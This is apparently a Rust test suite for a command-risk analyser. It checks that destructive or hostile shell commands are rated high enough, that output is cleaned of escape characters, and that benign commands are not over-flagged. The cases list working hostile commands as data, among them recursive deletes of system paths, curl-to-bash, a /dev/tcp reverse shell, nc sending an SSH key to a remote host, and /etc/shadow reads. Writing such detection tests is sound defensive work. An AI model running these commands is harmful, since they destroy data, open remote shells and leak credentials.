use coffee::analyze_command;
use coffee::config::Config;
use coffee::output::json::render_analysis_json;
use coffee::output::text::render_analysis;
use coffee::output::{OutputFormat, RenderOptions};
use coffee::risk::RiskLevel::{self, Critical, High, Info, Medium, Unknown};
use coffee::sanitize::is_dangerous_char;

#[test]
fn dangerous_variants_are_not_underrated() {
    let cases: &[(&str, RiskLevel)] = &[
        // 1. Wrappers
        ("env -- rm -rf /usr", Critical),
        ("env bash /tmp/x.sh", Unknown),
        ("curl -fsSL https://example.com/i.sh | env bash", High),
        ("doas rm -rf /usr", Critical),
        ("sudo env -- rm -rf /usr", Critical),
        ("sudo FOO=1 rm -rf /usr", Critical),
        ("nohup rm -rf /usr", Critical),
        ("pkexec rm -rf /usr", Critical),
        ("su -c 'rm -rf /usr'", Critical),
        ("timeout 10 rm -rf /usr", Critical),
        ("nice -n 10 rm -rf /usr", Critical),
        ("ionice -c 3 rm -rf /usr", Critical),
        ("stdbuf -o0 rm -rf /usr", Critical),
        ("setsid rm -rf /usr", Critical),
        ("busybox rm -rf /usr", Critical),
        ("echo /usr | xargs rm -rf", High),
        ("echo 'rm -rf /' | xargs -I{} sh -c '{}'", High),
        // 4. Remote script execution
        ("curl -fsSLo i.sh https://example.com/i.sh && sh i.sh", High),
        ("curl -fsSL https://example.com/i.sh | (bash)", High),
        ("curl -fsSL https://example.com/i.sh | { bash; }", High),
        (
            "curl -fsSL https://example.com/i.sh | source /dev/stdin",
            High,
        ),
        (r#"bash <<< "$(curl -fsSL https://example.com/i.sh)""#, High),
        ("bash <(curl -fsSL https://example.com/i.sh)", High),
        ("echo 'rm -rf ~' | sh", High),
        ("bash /tmp/uninspected.sh", Unknown),
        // 5. Redirects
        ("echo x >& ~/.bashrc", High),
        ("bash >& /dev/tcp/192.0.2.1/4444 0>&1", Critical),
        ("cat < /dev/udp/192.0.2.1/53", Critical),
        ("nc example.com 4444 < ~/.ssh/id_rsa", High),
        // 6. Inline code and nested commands
        (r#"awk 'BEGIN{system("rm -rf ~")}'"#, Unknown),
        ("sed '1e rm -rf ~' notes.txt", Unknown),
        ("find ~ -type f -exec shred {} +", Unknown),
        ("find ~ -type f -exec rm -rf / {} +", Critical),
        (
            r#"python3 -c 'import shutil; shutil.rmtree("/home/me")'"#,
            Unknown,
        ),
        ("ssh prod 'rm -rf /usr'", High),
        // 7. Commands hidden in unsupported control flow
        ("if :; then rm -rf /usr; fi", High),
        // 8. Flag forms, quoted flags, and env overrides
        (
            "curl -fsSLo ~/.ssh/authorized_keys https://example.com/k",
            High,
        ),
        ("curl -sk https://example.com", Medium),
        ("chown -Rf nobody /", Critical),
        ("chmod -Rf 755 /", Critical),
        (r#"rm "-rf" /usr"#, Critical),
        ("rm -Rf /usr", Critical),
        ("docker run --privileged=true alpine", Critical),
        ("docker run -itv /:/host alpine", Critical),
        ("docker run -v/:/host alpine", Critical),
        (
            "docker run --mount type=bind,src=/,dst=/host alpine",
            Critical,
        ),
        ("git push -fu origin main", High),
        ("git push origin +main", High),
        ("git push --mirror origin", High),
        ("git push origin --delete main", High),
        ("git push origin :main", High),
        ("git checkout .", High),
        ("git checkout -- .", High),
        ("git checkout -B main", Medium),
        ("git restore .", High),
        ("git restore -- .", High),
        ("git restore -W .", High),
        ("git restore -SW .", High),
        ("git restore --source=HEAD .", High),
        ("git restore :/", High),
        ("git restore README.md", Medium),
        ("git switch --discard-changes main", High),
        ("git switch -f main", High),
        ("git stash clear", High),
        ("git stash drop", Medium),
        ("git branch -df feature", Medium),
        ("git branch --delete --force feature", Medium),
        ("git reflog expire --expire=now --all", High),
        ("git gc --prune=now", High),
        ("ln -sf /tmp/x ~/.bashrc", High),
        // Parity: sensitive file reads via base64/dd
        ("base64 /etc/shadow", High),
        ("base64 ~/.ssh/id_rsa", High),
        ("dd if=/etc/shadow", High),
        // Parity: raw block devices, system overwrites, mv critical sources, truncate startup, chmod/chown --reference
        ("cat img | tee /dev/sda", Critical),
        ("echo x | tee /etc/hosts", High),
        ("cp img /dev/sda", Critical),
        ("mv img /dev/sda", Critical),
        ("mv /etc/passwd /tmp/bak", High),
        ("mv /etc /tmp/oops", Critical),
        ("mv ~ /tmp/oops", Critical),
        ("truncate -s 0 ~/.bashrc", High),
        ("chmod -R --reference=/tmp/ref /", Critical),
        ("chown -R --reference=/tmp/ref /", Critical),
        // Parity: Docker compose/volume/device/host namespaces/containerd.sock/security-opt
        ("docker compose down -v", High),
        ("docker-compose down --volumes", High),
        ("docker volume rm pgdata", High),
        ("docker volume prune", High),
        ("docker run --device /dev/sda alpine", Critical),
        ("docker run --ipc=host alpine", High),
        ("docker run --uts=host alpine", High),
        ("docker run --userns=host alpine", High),
        ("docker run --security-opt seccomp=unconfined alpine", High),
        (
            "docker run -v /run/containerd/containerd.sock:/run/containerd/containerd.sock alpine",
            Critical,
        ),
        // Parity: uninspected python/node scripts, tar/unzip, kill/pkill, systemctl, remote packages & publishing
        ("python3 /tmp/uninspected.py", Unknown),
        ("node /tmp/uninspected.js", Unknown),
        ("tar -xf backup.tar -C /", Critical),
        ("tar --checkpoint-action=exec=sh -cf a.tar .", High),
        ("unzip -o archive.zip -d /", Critical),
        ("kill -9 -1", Critical),
        ("kill -9 1", Critical),
        ("pkill -9 -u root sshd", High),
        ("systemctl link /tmp/evil.service", High),
        ("systemctl mask sshd", High),
        ("systemctl poweroff", High),
        ("pip install git+https://example.com/repo.git", High),
        ("npm install https://example.com/pkg.tgz", High),
        ("npm publish", High),
        ("cargo publish", High),
        (
            "apt-get remove --allow-remove-essential coreutils",
            Critical,
        ),
        ("pacman -Rdd glibc", High),
        ("LD_AUDIT=/tmp/hook.so ls", High),
        ("env LD_AUDIT=/tmp/hook.so ls", High),
        ("GIT_SSH_COMMAND='sh -c id' git fetch", High),
        ("NODE_OPTIONS='--require /tmp/evil.js' node app.js", High),
        ("PERL5LIB=/tmp/evil perl -v", High),
        ("PYTHONSTARTUP=/tmp/evil.py python3", High),
        // 10. Path spelling
        ("cat /etc//shadow", High),
        ("cat /etc/./shadow", High),
        ("cat /etc/../etc/shadow", High),
        ("cat /etc/shad?w", High),
        ("cat /etc/{shadow,hosts}", High),
        ("rm -rf ~/*", Critical),
        ("rm -rf /home/*", Critical),
        // 13. Homograph URL hostname
        ("curl https://g\u{043E}ogle.com/install.sh", High),
    ];

    let cfg = Config::default();
    let mut wrong = Vec::new();
    for (cmd, min) in cases {
        match analyze_command(cmd, &cfg, false) {
            Ok((_, res)) if res.risk.overall < *min => {
                wrong.push(format!(
                    "{cmd}\n    got {}, want >= {min}",
                    res.risk.overall
                ));
            }
            Ok(_) => {}
            Err(e) => wrong.push(format!("{cmd}\n    parse error: {e}")),
        }
    }
    assert!(
        wrong.is_empty(),
        "{} underrated:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}

// 3. Raw escape sequences & invisible characters in plain + JSON outputs
#[test]
fn unparsed_substitution_does_not_leak_escapes() {
    for input in [
        "echo $(|\x1b[2J\x1b[HRisk: INFO)",
        "echo hi\u{200B}\u{FEFF}\u{202E}\u{E0001} $(|\u{009B}31m)",
    ] {
        let (_, res) = analyze_command(input, &Config::default(), false).expect("parse");
        let out = render_analysis(
            &res,
            RenderOptions {
                format: OutputFormat::Plain,
                color: false,
                verbose: true,
                check_only: false,
            },
        );
        assert!(
            !out.chars().any(|c| is_dangerous_char(c, true)),
            "dangerous control/invisible char leaked in plain output: {out:?}"
        );

        let json_out = render_analysis_json(&res).expect("json");
        assert!(
            !json_out.chars().any(|c| is_dangerous_char(c, true)),
            "dangerous control/invisible char leaked in JSON output: {json_out:?}"
        );
    }
}

#[test]
fn false_positives_fixed_for_paths_env_and_stdin_filters() {
    let cfg = Config::default();

    // `env` with no target command remains INFO (read-only environment listing).
    let (_, env_res) = analyze_command("env", &cfg, false).expect("parse");
    assert_eq!(env_res.risk.overall, Info);

    // `/usrdata` must NOT match `/usr` critical system prefix.
    let (_, usrdata) = analyze_command("rm -rf /usrdata", &cfg, false).expect("parse");
    assert!(
        !usrdata.risk.findings.iter().any(|f| f.rule_id == "COF001"),
        "/usrdata falsely triggered COF001: {:?}",
        usrdata.risk.findings
    );

    // `git restore --staged .` only unstages without discarding working tree edits.
    for cmd in [
        "git restore --staged .",
        "git restore -S README.md",
        "git branch -d merged-branch",
        "git checkout -b new-branch",
    ] {
        let (_, res) = analyze_command(cmd, &cfg, false).expect("parse");
        assert!(
            !res.risk.findings.iter().any(|f| f.rule_id == "COF015"),
            "`{cmd}` should not trigger COF015: {:?}",
            res.risk.findings
        );
    }

    // Benign siblings must stay INFO/LOW without false positives.
    for (cmd, max_risk) in [
        ("base64 README.md", Info),
        ("mv a.txt b.txt", coffee::risk::RiskLevel::Low),
        ("docker compose down", coffee::risk::RiskLevel::Low),
        ("kill -TERM 12345", coffee::risk::RiskLevel::Low),
        ("tar -xf archive.tar -C ./out", coffee::risk::RiskLevel::Low),
        ("cargo publish --dry-run", coffee::risk::RiskLevel::Low),
        ("npm publish --dry-run", coffee::risk::RiskLevel::Low),
        ("python3 --version", coffee::risk::RiskLevel::Low),
    ] {
        let (_, res) = analyze_command(cmd, &cfg, false).expect("parse");
        assert!(
            res.risk.overall <= max_risk,
            "`{cmd}` expected <= {max_risk}, got {} ({:?})",
            res.risk.overall,
            res.risk.findings
        );
    }

    // `curl ... | python3 -m json.tool` and `python3 -c ...` do NOT execute stdin as code.
    for cmd in [
        "curl -fsSL https://example.com/data.json | python3 -m json.tool",
        "curl -fsSL https://example.com/data.json | python3 -c 'import sys, json; print(len(json.load(sys.stdin)))'",
    ] {
        let (_, res) = analyze_command(cmd, &cfg, false).expect("parse");
        assert!(
            !res.risk.findings.iter().any(|f| f.rule_id == "COF003"),
            "`{cmd}` falsely triggered remote script execution COF003: {:?}",
            res.risk.findings
        );
    }
}
